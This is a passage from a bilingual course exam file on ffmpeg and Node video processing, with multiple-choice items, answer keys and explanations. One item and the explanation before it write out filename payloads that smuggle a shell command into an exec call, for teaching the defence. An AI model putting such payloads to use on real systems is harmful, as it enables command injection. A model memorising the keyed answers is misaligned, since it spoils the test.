            'Mấy dấu nháy trông như phần phòng thủ và chúng chính là lỗ hổng. Kẻ tấn công cung cấp dấu nháy của riêng họ: dấu <code>"</code> của họ đóng cái tham số đang mở, dấu <code>;</code> của họ kết thúc câu lệnh, và dấu <code>#</code> của họ comment nốt phần còn lại của dòng. Đã tái hiện đầy đủ ở đây — lệnh <code>touch</code> đã chạy và file đã hiện ra, dưới quyền người dùng của tiến trình Node, với đúng môi trường của tiến trình đó. Cũng cái tên file ấy truyền cho <code>execFileSync</code> dưới dạng một phần tử argv chỉ sinh ra <code>Error opening input file</code>, và đó là kết cục ĐÚNG: một tên file chứa <code>;</code> chỉ là một tên file chứa <code>;</code>, và không có file nào như vậy tồn tại. Phương án 2 là một niềm tin phổ biến và sai trong trường hợp tổng quát: nháy đơn cũng bị đóng được bằng một nháy đơn nằm trong payload, và bạn quay lại vạch xuất phát. Phương án 3 giữ nguyên shell và dựa vào những cái cổng chưa bao giờ được thiết kế để làm sạch cho shell — biểu thức <code>DANGEROUS_EXT</code> của kho neo bằng <code>$</code> mà payload này kết thúc bằng <code>#</code>, còn phép kiểm họ thì chỉ muốn một MIME <code>video/*</code> do chính kẻ tấn công đặt. Timeout chặn được một cú treo, không chặn được một cú khai thác. Phương án 4 hiểu sai <code>normalize</code>, vốn là phép tính chuỗi trên các dấu phân cách và không có ý kiến gì về cú pháp shell.',
          ),
        }),

        // q19 · đáp án 3
        mcq({
          prompt: B(
            'Two candidate payloads were passed through <code>path.extname()</code>:' +
              code("\"clip.mp4\\\";touch /tmp/PWNED;#\"        → path.extname = \"\"\n\"clip.mp4\\\";touch INJECTION_PROOF;#\"  → path.extname = \".mp4\\\";touch INJECTION_PROOF;#\"") +
              'Why does the first one fail and the second survive intact?',
            'Hai payload ứng viên được cho đi qua <code>path.extname()</code>:' +
              code("\"clip.mp4\\\";touch /tmp/PWNED;#\"        → path.extname = \"\"\n\"clip.mp4\\\";touch INJECTION_PROOF;#\"  → path.extname = \".mp4\\\";touch INJECTION_PROOF;#\"") +
              'Vì sao cái đầu hỏng còn cái sau sống nguyên vẹn?',
          ),
          options: [
            B(
              'The first string embeds an absolute path, and Node\'s <code>path.extname()</code> refuses to return an extension whenever a string appears to restart from root mid-value, treating it as a malformed compound path.',
              'Chuỗi đầu nhúng một đường dẫn tuyệt đối, và <code>path.extname()</code> của Node từ chối trả về phần đuôi mỗi khi chuỗi bắt đầu lại từ thư mục gốc giữa chừng, coi đó là một đường dẫn ghép sai cú pháp.',
            ),
            B(
              'The first extension exceeds Node\'s built-in 16-character extension limit so <code>extname()</code> discards it, whereas the second happens to stay just under that threshold once the leading dot is excluded.',
              'Phần đuôi ở chuỗi đầu vượt quá giới hạn 16 ký tự tích hợp của Node nên <code>extname()</code> loại bỏ nó, trong khi chuỗi thứ hai tình cờ nằm dưới ngưỡng đó khi không tính dấu chấm mở đầu.',
            ),
            B(
              'The <code>#</code> in the first payload begins a URL fragment, so <code>extname()</code> strips everything from <code>#</code> onward before scanning for the last dot, leaving no valid extension behind.',
              'Dấu <code>#</code> trong payload đầu mở đầu một URL fragment, nên <code>extname()</code> cắt bỏ mọi thứ từ dấu <code>#</code> trở đi trước khi tìm dấu chấm cuối, khiến không còn đuôi hợp lệ nào để trả về.',
            ),
            B(
              '<code>extname()</code> inspects only the last path segment: the <code>/</code> in <code>/tmp/PWNED</code> makes the final segment <code>PWNED;#</code> (no dot, so <code>""</code>). Without a slash, everything after <code>.mp4</code> survives into the shell string.',
              '<code>extname()</code> chỉ xét đoạn cuối: dấu <code>/</code> trong <code>/tmp/PWNED</code> biến đoạn cuối thành <code>PWNED;#</code> (không có chấm nên trả <code>""</code>). Không có gạch chéo, cả đuôi sau <code>.mp4</code> lọt nguyên vào chuỗi shell.',
            ),
          ],
          correct: 3,
          explanation: EX(
            'A small detail with a large consequence, and it is the reason a first attempt at this exploit often "fails" and gets written off. <code>path.extname</code> looks only at the substring after the last separator: for <code>clip.mp4";touch /tmp/PWNED;#</code> that substring is <code>PWNED;#</code>, which contains no dot, so the function returns <code>""</code> and the caller falls back to a default extension — the payload destroyed itself with its own slash. Drop the slash and the whole string is one segment; <code>extname</code> returns everything from <code>.mp4</code> onward, tail included, and that tail goes straight into the command string. The durable lesson is not "watch out for slashes" but the one the fix encodes: never derive a filesystem path from a user-supplied name at all. <code>randomUUID() + \'.mp4\'</code> works for every container ffmpeg can read, because ffmpeg sniffs the format from the bytes rather than the extension. Options 1, 2 and 3 all invent rules Node does not have; the only rule in play is "last segment, last dot".',
            'Một chi tiết nhỏ với hậu quả lớn, và nó là lý do một lần thử khai thác đầu tiên hay "thất bại" rồi bị bỏ qua. <code>path.extname</code> chỉ nhìn vào phần chuỗi sau dấu phân cách cuối cùng: với <code>clip.mp4";touch /tmp/PWNED;#</code> thì phần đó là <code>PWNED;#</code>, vốn không chứa dấu chấm, nên hàm trả về <code>""</code> và người gọi lùi về một đuôi mặc định — payload đã tự huỷ bằng chính dấu gạch chéo của nó. Bỏ dấu gạch chéo đi thì cả chuỗi là một đoạn duy nhất; <code>extname</code> trả về mọi thứ từ <code>.mp4</code> trở đi, kèm cả cái đuôi, và cái đuôi đó đi thẳng vào chuỗi lệnh. Bài học bền vững không phải "coi chừng dấu gạch chéo" mà là điều mà chính cách vá mã hoá lại: đừng bao giờ suy một đường dẫn hệ thống file từ một cái tên do người dùng cung cấp. <code>randomUUID() + \'.mp4\'</code> chạy được với mọi container ffmpeg đọc được, vì ffmpeg đánh hơi định dạng từ các byte chứ không từ cái đuôi. Phương án 1, 2 và 3 đều bịa ra những quy tắc Node không có; quy tắc duy nhất đang có hiệu lực là "đoạn cuối, dấu chấm cuối".',
          ),
        }),

        // q20 · đáp án 2
        mcq({
          prompt: B(
            'A thumbnail job was timed against a 3-minute 640×360 MP4, three runs each, on an otherwise idle machine:' +
              code("-ss 00:02:50 TRƯỚC -i        59 ms   (3 lượt: 69/59/63)\n-i rồi -ss 00:02:50 (SAU)   548 ms   (3 lượt: 562/548/573)\n-ss 00:00:01 TRƯỚC -i        69 ms   (3 lượt: 64/69/66)\n-i rồi -ss 00:00:01 (SAU)    67 ms   (3 lượt: 86/67/68)") +
              'Which reading of these four rows is correct?',
            'Một job thumbnail được bấm giờ trên một MP4 3 phút 640×360, mỗi kiểu ba lượt, trên một máy đang rảnh:' +
              code("-ss 00:02:50 TRƯỚC -i        59 ms   (3 lượt: 69/59/63)\n-i rồi -ss 00:02:50 (SAU)   548 ms   (3 lượt: 562/548/573)\n-ss 00:00:01 TRƯỚC -i        69 ms   (3 lượt: 64/69/66)\n-i rồi -ss 00:00:01 (SAU)    67 ms   (3 lượt: 86/67/68)") +
              'Cách đọc nào đúng với bốn dòng này?',
          ),
          options: [
            B(
              'Placing <code>-ss</code> after <code>-i</code> incurs a fixed ~500 ms startup overhead while ffmpeg builds an output-seek filter graph; the 0:01 rows differ by only 2 ms because a one-second seek overlaps that setup with decoding.',
              'Đặt <code>-ss</code> sau <code>-i</code> tốn thêm khoảng 500 ms khởi động cố định để ffmpeg dựng đồ thị lọc cho kiểu tua output; hai dòng 0:01 chỉ lệch 2 ms vì lượt tua một giây đủ ngắn để chạy chồng lấn với bước khởi tạo đó.',
            ),
            B(
              'The timing gap comes from keyframe spacing: near 2:50 the nearest keyframe is far back so ffmpeg must decode forward regardless of flag order, and row one is fast only because that exact timestamp happened to fall on a keyframe.',
              'Khoảng chênh thời gian do mật độ keyframe: gần mốc 2:50 keyframe gần nhất nằm rất xa nên ffmpeg phải giải mã tiến bất kể thứ tự cờ, và dòng đầu nhanh chỉ vì mốc thời gian cụ thể đó tình cờ rơi đúng một keyframe.',
            ),
            B(
              'Before <code>-i</code> is fast input seeking via the container index (~59–69 ms flat); after <code>-i</code> decodes and discards from frame zero so cost scales with offset (548 ms at 2:50 vs 67 ms at 0:01), hiding the bug on short clips.',
              'Trước <code>-i</code> là tua input nhanh qua chỉ mục container (~59–69 ms gần như phẳng); sau <code>-i</code> giải mã rồi bỏ từ frame 0 nên chi phí tăng theo độ lệch (548 ms ở 2:50 so với 67 ms ở 0:01), khiến bug ẩn mình trên clip ngắn.',
            ),
            B(
              'Both flag orders perform the same seek, and the 548 ms row reflects the JPEG encoder instead: frames late in a video accumulate more inter-frame residuals, making them much heavier to compress into a still thumbnail.',
              'Cả hai vị trí cờ đều tua giống nhau, còn mức 548 ms là do bộ encode JPEG: các frame nằm cuối video tích luỹ nhiều phần dư liên khung hình hơn nên tốn nhiều công sức nén thành một ảnh thumbnail tĩnh.',
            ),
          ],
          correct: 2,
          explanation: EX(
            'The four rows are a two-by-two design and the interaction is the answer: the placement only matters when the offset is large. Input seeking uses the container index to jump to the nearest keyframe at or before the target and decodes a few frames forward, so its cost barely moves between a 1-second and a 170-second offset. Output seeking decodes the file from the beginning and throws frames away until the timestamp arrives, so its cost is proportional to how far in you asked for. The ratio here is 9.3×, not the 318× the course quotes — that figure was measured on a much longer, much larger file, and the ratio scales with duration and resolution, which is why the exam asks about the mechanism rather than the number. The trade for input seeking is accuracy: you land on the nearest keyframe, which is fine for a thumbnail and not fine for "the frame at exactly 00:04:17.32", where you use a coarse <code>-ss</code> before <code>-i</code> and a fine one after. Options 1 and 4 invent fixed costs that the fourth row disproves. Option 2 gets keyframes backwards — a distant keyframe is what input seeking handles well.',
            'Bốn dòng này là một thiết kế hai-nhân-hai và chính sự tương tác mới là câu trả lời: vị trí đặt chỉ quan trọng khi độ lệch LỚN. Tua phía input dùng chỉ mục container để nhảy tới keyframe gần nhất ở hoặc trước đích rồi giải mã tiến vài frame, nên chi phí của nó gần như không nhúc nhích giữa độ lệch 1 giây và 170 giây. Tua phía output giải mã file từ đầu và vứt frame đi tới khi mốc thời gian tới, nên chi phí tỉ lệ với việc bạn hỏi tới chỗ nào. Tỉ số ở đây là 9,3 lần, không phải 318 lần như giáo trình trích — con số đó đo trên một file dài hơn và lớn hơn nhiều, và tỉ số này tăng theo thời lượng lẫn độ phân giải, đó là lý do đề hỏi CƠ CHẾ chứ không hỏi con số. Cái giá của tua phía input là độ chính xác: bạn rơi vào keyframe gần nhất, vốn ổn với một thumbnail và không ổn với "đúng frame ở 00:04:17.32", nơi bạn dùng một <code>-ss</code> thô trước <code>-i</code> và một cái tinh ở sau. Phương án 1 và 4 bịa ra những chi phí cố định mà dòng thứ tư bác bỏ. Phương án 2 hiểu ngược về keyframe — một keyframe ở xa đúng là thứ mà tua phía input xử lý tốt.',
          ),
        }),

        // q21 · đáp án 0
        mcq({
          prompt: B(
            'A clip was encoded three ways and each result probed:' +
              code("p444          pix_fmt=yuv444p  profile=High 4:4:4 Predictive\np444-copyfmt  pix_fmt=yuv444p  profile=High 4:4:4 Predictive\np420          pix_fmt=yuv420p  profile=High") +
              'The middle row is a re-encode of the first with <code>-c:v libx264 -crf 23 -preset veryfast</code> and nothing else. What does it demonstrate, and what does it cost you in production?',
            'Một clip được encode ba kiểu và mỗi kết quả được probe:' +
              code("p444          pix_fmt=yuv444p  profile=High 4:4:4 Predictive\np444-copyfmt  pix_fmt=yuv444p  profile=High 4:4:4 Predictive\np420          pix_fmt=yuv420p  profile=High") +
              'Dòng giữa là bản encode lại của dòng đầu với <code>-c:v libx264 -crf 23 -preset veryfast</code> và không gì khác. Nó chứng minh điều gì, và trên production nó khiến bạn trả giá gì?',
          ),
          options: [
            B(
              '<code>libx264</code> inherits the input pixel format unless you specify one, so 4:4:4 sources land in High 4:4:4 Predictive — which black-screens on Safari and QuickTime. Always add <code>-pix_fmt yuv420p</code> to your baseline recipe.',
              '<code>libx264</code> thừa kế pixel format từ nguồn nếu bạn không chỉ định, khiến nguồn 4:4:4 rơi vào profile High 4:4:4 Predictive — gây đen màn hình trên Safari và QuickTime. Hãy luôn thêm <code>-pix_fmt yuv420p</code> vào công thức nền.',
            ),
            B(
              'Specifying <code>-crf</code> alongside <code>-preset</code> disables libx264\'s automatic downsampling to 4:2:0 because constant-rate-factor mode locks the input chroma plane; dropping <code>-preset</code> restores automatic 4:2:0 conversion.',
              'Truyền <code>-crf</code> cùng <code>-preset</code> sẽ tắt bước tự hạ mẫu xuống 4:2:0 của libx264 vì chế độ CRF khoá mặt phẳng chroma đầu vào; chỉ cần bỏ <code>-preset</code> đi là bộ encode sẽ tự chuyển về 4:2:0 như mặc định.',
            ),
            B(
              'It is a container metadata quirk: MP4 cannot update the pixel-format header on a stream that was previously 4:4:4, so <code>ffprobe</code> reports the stale tag even though the frames were converted; remuxing into a fresh MP4 fixes it.',
              'Đó chỉ là lỗi siêu dữ liệu của container: MP4 không cập nhật được nhãn pixel format trên luồng từng là 4:4:4 nên <code>ffprobe</code> báo giá trị cũ dù pixel đã chuyển; remux sang một file MP4 mới sẽ khiến probe khớp thực tế.',
            ),
            B(
              'The H.264 profile — not the pixel format — is what breaks older Apple decoders, because High 4:4:4 Predictive is a Main-profile extension; setting <code>-profile:v baseline</code> fixes playback and switches chroma subsampling automatically.',
              'Chính profile H.264 — chứ không phải pixel format — mới làm bộ giải mã Apple từ chối, vì High 4:4:4 Predictive là phần mở rộng của profile Main; chỉ cần đặt <code>-profile:v baseline</code> là phát được và chroma sẽ tự đổi theo.',
            ),
          ],
          correct: 0,
          explanation: EX(
            'The measurement isolates one variable. The first file was deliberately encoded 4:4:4. The second re-encodes it with a normal-looking recipe that names a codec, a CRF and a preset but no pixel format — and the chroma subsampling passes straight through, profile and all. The third adds <code>-pix_fmt yuv420p</code> and lands in plain High. Sources that arrive as 4:2:2 or 4:4:4 are not exotic: ProRes, screen recordings and some camera formats all do it, so this reaches production through ordinary uploads. The consequence is the Safari black screen, which is the worst kind of bug to catch late because it needs hardware to reproduce. Note the honest boundary here: the pixel format and profile above were measured; the Safari decoder behaviour is a cited fact this environment cannot test. Option 2 invents an interaction — CRF and preset control rate and search effort and have nothing to do with chroma. Option 3 is wrong about MP4, which signals the format fine; the probe is reading the real stream. Option 4 confuses cause and effect: the profile is chosen <em>because</em> of the pixel format, and forcing baseline would also disable features you want while still leaving 4:4:4 unrepresentable.',
            'Phép đo cô lập đúng một biến. File đầu được cố ý encode ở 4:4:4. File thứ hai encode lại nó bằng một công thức trông rất bình thường, có nêu codec, CRF và preset nhưng không nêu pixel format — và phần hạ mẫu chroma đi thẳng qua, kéo theo cả profile. File thứ ba thêm <code>-pix_fmt yuv420p</code> và rơi vào profile High thường. Những nguồn tới ở dạng 4:2:2 hay 4:4:4 không hề kỳ lạ: ProRes, bản ghi màn hình và một số định dạng máy quay đều vậy, nên nó vào production qua những lượt upload hết sức bình thường. Hậu quả là màn hình đen trên Safari, kiểu bug tệ nhất để phát hiện muộn vì muốn tái hiện phải có phần cứng. Hãy để ý ranh giới trung thực ở đây: pixel format và profile bên trên là ĐO ĐƯỢC; còn hành vi của bộ giải mã Safari là một dữ kiện TRÍCH DẪN mà môi trường này không kiểm được. Phương án 2 bịa ra một tương tác — CRF và preset điều khiển tốc độ bit và công sức tìm kiếm, chẳng liên quan gì tới chroma. Phương án 3 sai về MP4, vốn báo hiệu định dạng bình thường; probe đang đọc đúng luồng thật. Phương án 4 lẫn nguyên nhân với kết quả: profile được chọn VÌ pixel format, và ép baseline còn tắt luôn những tính năng bạn cần trong khi vẫn không biểu diễn được 4:4:4.',
          ),
        }),

        // q22 · đáp án 2
        mcq({
          prompt: B(
            'The same 3,645,995-byte MP4 was remuxed twice and the atom order dumped:' +
              code("nofs  size=3645995  6 atom đầu: ftyp free mdat moov mvhd trak\nfs    size=3645995  6 atom đầu: ftyp moov mvhd trak tkhd edts") +
              'The second used <code>-movflags +faststart</code>. Read the two rows: what changed, what did not, and what does it buy?',
            'Cùng một MP4 3.645.995 byte được remux hai lần và thứ tự atom được dump ra:' +
              code("nofs  size=3645995  6 atom đầu: ftyp free mdat moov mvhd trak\nfs    size=3645995  6 atom đầu: ftyp moov mvhd trak tkhd edts") +
              'Hãy đọc hai dòng: cái gì đổi, cái gì không, và nó mua được gì?',
          ),
          options: [
            B(
              'The flag re-encoded the stream with a shorter GOP so the index could be placed up front; the byte counts match by coincidence because extra keyframes offset the smaller index, buying faster seeks at a slight quality loss.',
              'Cờ này encode lại luồng với GOP ngắn hơn để ghi chỉ mục lên trước; hai kích thước bằng nhau chỉ là trùng hợp do thêm keyframe bù vào phần chỉ mục nhỏ hơn, đổi một chút chất lượng lấy tốc độ tua nhanh hơn.',
            ),
            B(
              'The flag inserted a reserved <code>free</code> padding atom at the front of the file so later container edits can expand the index in place; the playback speedup comes from that pre-allocated header space rather than index placement.',
              'Cờ này chèn thêm một atom đệm <code>free</code> dành sẵn ở đầu file để các lần sửa sau nới chỉ mục tại chỗ; tốc độ phát tăng lên nhờ vùng header chừa sẵn đó chứ không phải nhờ việc dời vị trí chỉ mục.',
            ),
            B(
              'No re-encoding happened (identical 3,645,995-byte size): this remux moved the <code>moov</code> index from after <code>mdat</code> to right after <code>ftyp</code>, so players read the index on the first request and start immediately.',
              'Không có lượt encode lại nào (kích thước giữ nguyên 3.645.995 byte): lượt remux này dời chỉ mục <code>moov</code> từ sau <code>mdat</code> lên ngay sau <code>ftyp</code>, giúp trình phát đọc chỉ mục ngay request đầu và phát lập tức.',
            ),
            B(
              'The flag split <code>mdat</code> into interleaved movie fragments — which is why <code>mdat</code> disappears from the first six atoms — distributing the index across the file so progressive HTTP download can decode chunks on the fly.',
              'Cờ này chia nhỏ <code>mdat</code> thành các mảnh xen kẽ — đó là lý do <code>mdat</code> biến mất khỏi sáu atom đầu — rải chỉ mục khắp file để tải HTTP progressive có thể giải mã từng mẩu ngay khi tải về.',
            ),
          ],
          correct: 2,
          explanation: EX(
            'Two facts do all the work. The byte counts are identical, so no pixels were touched — this is a remux, and it is cheap. And the atom order changed: <code>moov</code> moved from third position (after <code>mdat</code>, the media payload) to second, right behind <code>ftyp</code>. That index is what says where every frame lives, so a player that does not have it cannot decode anything. With the index at the front the first Range request already contains it. Without it the player must fetch the tail first; a client that speaks Range does that in two requests, but a naive one downloads the whole file before the first frame appears. Note <code>mdat</code> is simply below the sixth atom in the second listing, not gone — the six-atom window just fills up with <code>moov</code>\'s children once <code>moov</code> comes first. Option 1 is contradicted by the equal sizes. Option 2 has the <code>free</code> atom backwards: it is present in the <em>un</em>-flagged file, as leftover space where the header was rewritten. Option 4 describes fragmented MP4, which is a different flag (<code>frag_keyframe+empty_moov</code>) with a different purpose.',
            'Hai dữ kiện làm hết mọi việc. Số byte giống hệt nhau, nên không có pixel nào bị đụng tới — đây là một lượt remux, và nó rẻ. Và thứ tự atom đã đổi: <code>moov</code> dời từ vị trí thứ ba (sau <code>mdat</code>, tức phần dữ liệu media) lên vị trí thứ hai, ngay sau <code>ftyp</code>. Chính cái chỉ mục đó nói frame nào nằm ở đâu, nên một trình phát chưa có nó thì chẳng giải mã được gì. Với chỉ mục nằm ở đầu, lượt yêu cầu Range đầu tiên đã chứa sẵn nó. Không có nó thì trình phát phải lấy phần đuôi trước; một client biết nói Range làm việc đó trong hai lượt yêu cầu, còn một client ngây thơ thì tải cả file về rồi frame đầu tiên mới hiện. Lưu ý <code>mdat</code> chỉ nằm dưới atom thứ sáu trong danh sách thứ hai chứ không biến mất — cửa sổ sáu atom bị lấp đầy bởi các atom con của <code>moov</code> một khi <code>moov</code> lên trước. Phương án 1 bị chính hai con số kích thước bằng nhau bác bỏ. Phương án 2 nói ngược về atom <code>free</code>: nó có mặt trong file KHÔNG có cờ, như phần không gian thừa chỗ header bị viết lại. Phương án 4 mô tả MP4 phân mảnh, vốn là một cờ khác (<code>frag_keyframe+empty_moov</code>) với mục đích khác.',
          ),
        }),

        // q23 · đáp án 1
        mcq({
          prompt: B(
            'A 10-second 720p MP4 that is already H.264 + AAC was processed two ways, three runs each:' +
              code("-c copy -movflags +faststart          63 ms   (3 lượt: 63/63/63)\nre-encode crf23 preset medium        922 ms   (3 lượt: 878/922/840)\nkích thước: nguồn 3645995 · copy 3645995 · re-encode 3481119") +
              'A user complains their upload takes 40 seconds to start playing. Which path, and how do you decide?',
            'Một MP4 720p dài 10 giây vốn đã là H.264 + AAC được xử lý hai kiểu, mỗi kiểu ba lượt:' +
              code("-c copy -movflags +faststart          63 ms   (3 lượt: 63/63/63)\nre-encode crf23 preset medium        922 ms   (3 lượt: 878/922/840)\nkích thước: nguồn 3645995 · copy 3645995 · re-encode 3481119") +
              'Một người dùng than rằng bản upload của họ mất 40 giây mới bắt đầu phát. Chọn đường nào, và quyết định thế nào?',
          ),
          options: [
            B(
              'Re-encode, because the copy path produces the exact same byte count and therefore changed nothing; a 40-second startup delay comes from excessive video bitrate, and only a higher CRF shrinks the data needed for the first frame.',
              'Encode lại, vì nhánh copy cho ra đúng số byte cũ nên chẳng thay đổi gì; độ trễ khởi phát 40 giây là do bitrate video quá cao, và chỉ tăng CRF để nén nhỏ lại mới rút ngắn được thời gian tới frame đầu tiên.',
            ),
            B(
              'Run <code>ffprobe</code> first; if already H.264 + AAC, use <code>-c copy -movflags +faststart</code> (63 ms vs 922 ms) to move the container index losslessly instead of wasting 14× CPU and adding generation loss.',
              'Chạy <code>ffprobe</code> trước; nếu đã là H.264 + AAC thì dùng <code>-c copy -movflags +faststart</code> (63 ms so với 922 ms) để dời chỉ mục container không mất chất lượng, thay vì tốn gấp 14 lần CPU và làm mờ thêm.',
            ),
            B(
              'Always re-encode, because <code>-c copy</code> bypasses the MP4 muxer and cannot apply <code>-movflags</code> to copied packets; the 63 ms run simply exited early without relocating the <code>moov</code> atom.',
              'Luôn encode lại, vì <code>-c copy</code> bỏ qua muxer MP4 nên không áp được <code>-movflags</code> lên các gói tin sao chép; lượt chạy 63 ms chỉ thoát sớm mà thực chất không hề dời atom <code>moov</code> lên đầu.',
            ),
            B(
              'Neither — a 40-second start is purely a network delivery issue, so fix it by raising the CDN cache TTL and enabling HTTP/2 push for the opening megabyte instead of modifying the uploaded MP4 file at all.',
              'Không chọn cách nào — 40 giây mới phát thuần tuý là vấn đề truyền tải mạng, nên cách sửa là tăng TTL cache trên CDN và bật HTTP/2 push cho megabyte mở đầu thay vì đụng vào file MP4 người dùng tải lên.',
            ),
          ],
          correct: 1,
          explanation: EX(
            'A slow start on an otherwise fine file is usually the index at the tail, and the previous question showed what fixes it: move <code>moov</code> to the front. That is a container operation, so <code>-c copy</code> applies — the streams are passed through untouched while the muxer rewrites the layout. Measured here at 63 ms against 922 ms for a full re-encode of the same ten seconds, and the copy is lossless by construction. The decision procedure is what matters more than the numbers: run <code>ffprobe</code>, look at <code>codec_name</code> for both streams, and only re-encode when something is actually wrong — a codec the browser cannot play, a pixel format Safari rejects, a resolution above your ladder. Note also that the re-encode produced a <em>smaller</em> file (3,481,119 vs 3,645,995) and that is not a reason to do it: the bytes came off as lost detail. Option 1 misreads "byte-identical" — the copy output is the same <em>size</em>, not the same layout, which is exactly the change that was needed. Option 3 is false and easy to check; <code>-movflags</code> is a muxer option and works with stream copy, which is the entire basis of the fast path. Option 4 addresses caching, which does nothing for a client that must read the tail before it can decode.',
            'Một file bình thường mà khởi động chậm thì thủ phạm thường là chỉ mục nằm ở đuôi, và câu trước đã cho thấy cái gì vá được: dời <code>moov</code> lên đầu. Đó là một thao tác CONTAINER, nên <code>-c copy</code> áp dụng được — các luồng được cho đi qua nguyên vẹn trong khi muxer viết lại bố cục. Đo ở đây là 63 ms so với 922 ms cho một lượt encode lại đầy đủ đúng mười giây đó, và bản copy thì theo cấu tạo là không mất chất lượng. Cái quan trọng hơn con số là QUY TRÌNH QUYẾT ĐỊNH: chạy <code>ffprobe</code>, nhìn <code>codec_name</code> của cả hai luồng, và chỉ encode lại khi có thứ gì thật sự sai — một codec trình duyệt không phát được, một pixel format Safari từ chối, một độ phân giải cao hơn bậc thang của bạn. Cũng lưu ý rằng lượt encode lại cho ra một file NHỎ HƠN (3.481.119 so với 3.645.995) và đó không phải lý do để làm: số byte đó mất đi dưới dạng chi tiết đã mất. Phương án 1 đọc sai chữ "giống hệt từng byte" — output của lượt copy có cùng KÍCH THƯỚC chứ không cùng bố cục, và chính thay đổi bố cục mới là thứ cần thiết. Phương án 3 sai và dễ kiểm; <code>-movflags</code> là một tuỳ chọn của muxer và chạy được với stream copy, đó chính là toàn bộ nền tảng của đường nhanh. Phương án 4 nói về cache, vốn chẳng giúp gì cho một client buộc phải đọc phần đuôi trước khi giải mã được.',
          ),
        }),

        // q24 · đáp án 3
        mcq({
          prompt: B(
            'Two scale filters were run against a 640×360 source, both targeting height 357:' +
              code("-vf \"scale=-1:357\"  → [libx264] width not divisible by 2 (635x357)\n-vf \"scale=-2:357\"  → [libx264] height not divisible by 2 (634x357)") +
              'Both failed. What is the rule, and what is the correct filter?',
            'Hai bộ lọc scale được chạy trên nguồn 640×360, cả hai nhắm chiều cao 357:' +
              code("-vf \"scale=-1:357\"  → [libx264] width not divisible by 2 (635x357)\n-vf \"scale=-2:357\"  → [libx264] height not divisible by 2 (634x357)") +
              'Cả hai đều hỏng. Quy tắc là gì, và bộ lọc đúng là gì?',
          ),
          options: [
            B(
              '<code>-2</code> is honored only in the height slot; in the width slot ffmpeg parses it as a literal negative value and libx264 rounds it unpredictably, so write <code>scale=357:-2</code> and let the filter transpose the axes.',
              '<code>-2</code> chỉ có tác dụng ở vị trí chiều cao; đặt ở vị trí chiều rộng thì ffmpeg hiểu như một số âm theo nghĩa đen khiến libx264 làm tròn khó đoán, nên hãy viết <code>scale=357:-2</code> để bộ lọc tự hoán vị trục.',
            ),
            B(
              'Both errors come from 4:2:0 chroma subsampling rejecting odd sizes; adding <code>-pix_fmt yuv444p</code> lifts the even-dimension requirement cleanly so both filters work as written with full browser compatibility.',
              'Cả hai lỗi đều do hạ mẫu chroma 4:2:0 từ chối kích thước lẻ; thêm <code>-pix_fmt yuv444p</code> sẽ gỡ hẳn ràng buộc kích thước chẵn để cả hai bộ lọc chạy y như đã viết mà vẫn tương thích đầy đủ mọi trình duyệt.',
            ),
            B(
              'The defect is inside <code>scale</code> rather than libx264: computing a non-integer aspect ratio requires explicit <code>flags=bicubic</code> because the default nearest-neighbor scaler rejects odd intermediate dimensions.',
              'Lỗi nằm trong bộ lọc <code>scale</code> chứ không phải libx264: khi tính tỉ lệ khung hình không nguyên cần truyền tường minh <code>flags=bicubic</code> vì bộ nội suy nearest-neighbor mặc định từ chối kích thước trung gian lẻ.',
            ),
            B(
              'H.264 4:2:0 needs both dimensions even. <code>-2</code> rounds only the computed side to even (634), leaving the hardcoded odd <code>357</code> to fail; use <code>-2</code> and an even target: <code>scale=-2:356</code>.',
              'H.264 4:2:0 đòi cả hai chiều đều chẵn. <code>-2</code> chỉ làm tròn chiều được tự tính sang số chẵn (634), còn số <code>357</code> bạn gõ tay vẫn lẻ nên lỗi chuyển sang chiều cao; hãy dùng <code>-2</code> kèm đích chẵn như <code>scale=-2:356</code>.',
            ),
          ],
          correct: 3,
          explanation: EX(
            'The second row is the part that catches people who already know the <code>-1</code> versus <code>-2</code> rule. In 4:2:0 the chroma planes are half resolution on both axes, so an odd width or an odd height has no valid chroma sample count and libx264 refuses. <code>-1</code> derives the free dimension from the aspect ratio and cheerfully returns 635. <code>-2</code> derives it and rounds to 634 — the fix works, and the error simply relocates to the dimension it never touched, because 357 came from the command line. So the habit is two-sided: use <code>-2</code> for the computed side <em>and</em> keep the side you write even. In a ladder, that means the rung heights should be 360, 720, 1080 rather than anything you arrived at by dividing. Option 1 invents a positional asymmetry; <code>-2</code> works in either slot. Option 2 is technically true about where the constraint comes from and operationally terrible — moving the whole pipeline to 4:4:4 to avoid rounding is exactly how you produce the Safari black screen from the earlier question. Option 3 invents a scaler requirement; <code>flags</code> selects the resampling kernel and has no bearing on parity.',
            'Dòng thứ hai mới là phần bẫy được cả những người vốn đã biết quy tắc <code>-1</code> so với <code>-2</code>. Trong 4:2:0, các mặt phẳng chroma có độ phân giải bằng một nửa trên cả hai trục, nên một chiều rộng lẻ hay một chiều cao lẻ đều không có số mẫu chroma hợp lệ và libx264 từ chối. <code>-1</code> suy chiều tự do từ tỉ lệ khung hình rồi vui vẻ trả về 635. <code>-2</code> cũng suy ra rồi làm tròn về 634 — cách vá có tác dụng, và lỗi chỉ đơn giản là dời sang cái chiều mà nó không hề đụng tới, vì 357 đến từ dòng lệnh. Nên thói quen phải có hai vế: dùng <code>-2</code> cho chiều được tính VÀ giữ cho chiều bạn tự viết cũng chẵn. Trong một bậc thang, điều đó nghĩa là chiều cao các bậc nên là 360, 720, 1080 chứ đừng là con số bạn có được từ một phép chia. Phương án 1 bịa ra một sự bất đối xứng theo vị trí; <code>-2</code> chạy ở cả hai ô. Phương án 2 về mặt kỹ thuật thì đúng về nguồn gốc ràng buộc và về mặt vận hành thì tệ hại — dời cả pipeline sang 4:4:4 để né chuyện làm tròn đúng là cách bạn tạo ra màn hình đen của Safari ở câu trước. Phương án 3 bịa ra một yêu cầu của bộ scale; <code>flags</code> chọn kernel lấy mẫu lại và không liên quan gì tới tính chẵn lẻ.',
          ),
        }),

        /* ── Chương 4 — âm thanh (6 câu) ──────────────────────────────────── */

        // q25 · đáp án 2
        mcq({
          prompt: B(
            'An MP3 decoder was run over pipes instead of temp files, and the output byte count was recorded:' +
              code("cat quiet.mp3 | ffmpeg -i pipe:0 -f s16le -acodec pcm_s16le -ac 1 -ar 16000 pipe:1 | wc -c\n→ 256662\n\n(8.0 s × 16000 samples/s × 2 bytes × 1 channel = 256,000)") +
              'Which claim about this shape is true?',
            'Một bộ giải mã MP3 được chạy qua pipe thay vì file tạm và số byte đầu ra được ghi lại:' +
